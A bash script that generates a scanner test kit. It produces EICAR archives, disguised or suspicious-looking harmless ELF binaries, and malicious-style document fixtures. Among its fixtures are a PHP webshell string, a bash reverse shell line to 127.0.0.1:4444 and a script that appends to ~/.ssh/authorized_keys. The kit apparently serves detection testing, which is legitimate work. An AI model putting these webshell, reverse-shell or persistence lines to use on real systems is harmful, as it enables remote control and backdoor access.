#!/usr/bin/env bash
set -euo pipefail

KIT="${KESTREL_TESTKIT:-/tmp/kestrel_testkit}"
rm -rf "$KIT"
mkdir -p "$KIT" "$KIT/ransom_sandbox"

# 1. EICAR plain, .zip, .tar.gz, double-zipped
EICAR='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s' "$EICAR" > "$KIT/eicar.com"
python3 - <<PY
import io, tarfile, zipfile
kit = "$KIT"
eicar = b"$EICAR"
with zipfile.ZipFile(f"{kit}/eicar.zip", "w") as z:
    z.writestr("eicar.com", eicar)
with tarfile.open(f"{kit}/eicar.tar.gz", "w:gz") as t:
    ti = tarfile.TarInfo("eicar.com")
    ti.size = len(eicar)
    t.addfile(ti, io.BytesIO(eicar))
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as z:
    z.writestr("eicar.com", eicar)
with zipfile.ZipFile(f"{kit}/eicar_double.zip", "w") as z2:
    z2.writestr("inner.zip", buf.getvalue())
PY

# 2. Harmless C binaries: clean_hello_elf, fuzzy_variant, -z execstack, ptrace/dlopen/mprotect, disguised
cat > "$KIT/_hello.c" << 'EOF'
#include <stdio.h>
int main(void) { printf("hello kestrel\n"); return 0; }
EOF
gcc "$KIT/_hello.c" -o "$KIT/clean_hello_elf"
cp "$KIT/clean_hello_elf" "$KIT/fuzzy_variant"
python3 -c "p='$KIT/fuzzy_variant'; b=bytearray(open(p,'rb').read()); b[-16:]=b'KESTREL_FUZZY_V2'; open(p,'wb').write(b)"
cp "$KIT/clean_hello_elf" "$KIT/photo.jpg"
cp "$KIT/clean_hello_elf" "$KIT/invoice.pdf.exe"
if command -v upx >/dev/null 2>&1 && [ -f /bin/ls ]; then
    cp /bin/ls "$KIT/upx_packed_ls"
    upx -q "$KIT/upx_packed_ls" >/dev/null 2>&1 || true
fi
rm -f "$KIT/_hello.c"

cat > "$KIT/_execstack.c" << 'EOF'
int main(void) { return 0; }
EOF
gcc -z execstack "$KIT/_execstack.c" -o "$KIT/elf_execstack"
rm -f "$KIT/_execstack.c"

cat > "$KIT/_sus.c" << 'EOF'
#include <dlfcn.h>
#include <sys/mman.h>
#include <sys/ptrace.h>
int main(void) {
    ptrace(PTRACE_TRACEME, 0, 0, 0);
    dlopen("libc.so.6", RTLD_LAZY);
    mprotect(0, 4096, PROT_READ | PROT_WRITE | PROT_EXEC);
    return 0;
}
EOF
gcc "$KIT/_sus.c" -ldl -o "$KIT/elf_suspicious_imports"
rm -f "$KIT/_sus.c"

# 3. Inert text files holding YARA rule strings
printf '<?php system($_GET["cmd"]); ?>\n' > "$KIT/yara_webshell.txt"
printf '#!/bin/sh\nbash -i >& /dev/tcp/127.0.0.1/4444 0>&1\n' > "$KIT/yara_revshell.txt"

# 4. DocMedia fixtures (PDF OpenAction+JS, DOCX remote template, SVG script, encrypted/7z unscannable)
python3 - <<PY
import zipfile
kit = "$KIT"
with open(f"{kit}/mal_openaction.pdf", "wb") as f:
    f.write(b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n%%EOF\n")
with open(f"{kit}/weaponized_doc.pdf", "wb") as f:
    f.write(b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n%%EOF\n")
with open(f"{kit}/polyglot_image.png", "wb") as f:
    import zlib, struct
    ihdr = struct.pack(">IIBBBBB", 4, 4, 8, 2, 0, 0, 0)
    def ch(t, d): return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)
    png = b"\x89PNG\r\n\x1a\n" + ch(b"IHDR", ihdr) + ch(b"IDAT", zlib.compress(b"\x00\x11\x22\x33"*4)) + ch(b"IEND", b"")
    elf = bytearray(64); elf[0:4]=b"\x7fELF"; elf[4]=2; elf[5]=1; elf[6]=1
    f.write(png + bytes(elf))
with zipfile.ZipFile(f"{kit}/mal_remote.docx", "w") as z:
    z.writestr("[Content_Types].xml", "<Types/>")
    z.writestr("word/_rels/settings.xml.rels", '<Relationships><Relationship Type="attachedTemplate" Target="http://example.invalid/t.dotm" TargetMode="External"/></Relationships>')
with open(f"{kit}/mal_xss.svg", "w") as f:
    f.write('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')
with open(f"{kit}/rtf_objdata.rtf", "w") as f:
    f.write(r'{\rtf1{\object{\*\objdata d0cf11e0a1b11ae1}}}')
with open(f"{kit}/persistence_drop_sim.py", "w") as f:
    f.write("#!/usr/bin/env python3\nimport os\nos.system('echo key >> ~/.ssh/authorized_keys')\n")
with open(f"{kit}/unscannable_7z.7z", "wb") as f:
    f.write(b"7z\xbc\xaf\x27\x1c\x00\x04" + b"\x00" * 32)
with open(f"{kit}/clean_hello.txt", "w") as f:
    f.write("Hello Kestrel clean document.\n")
PY

echo "Testkit created at $KIT"
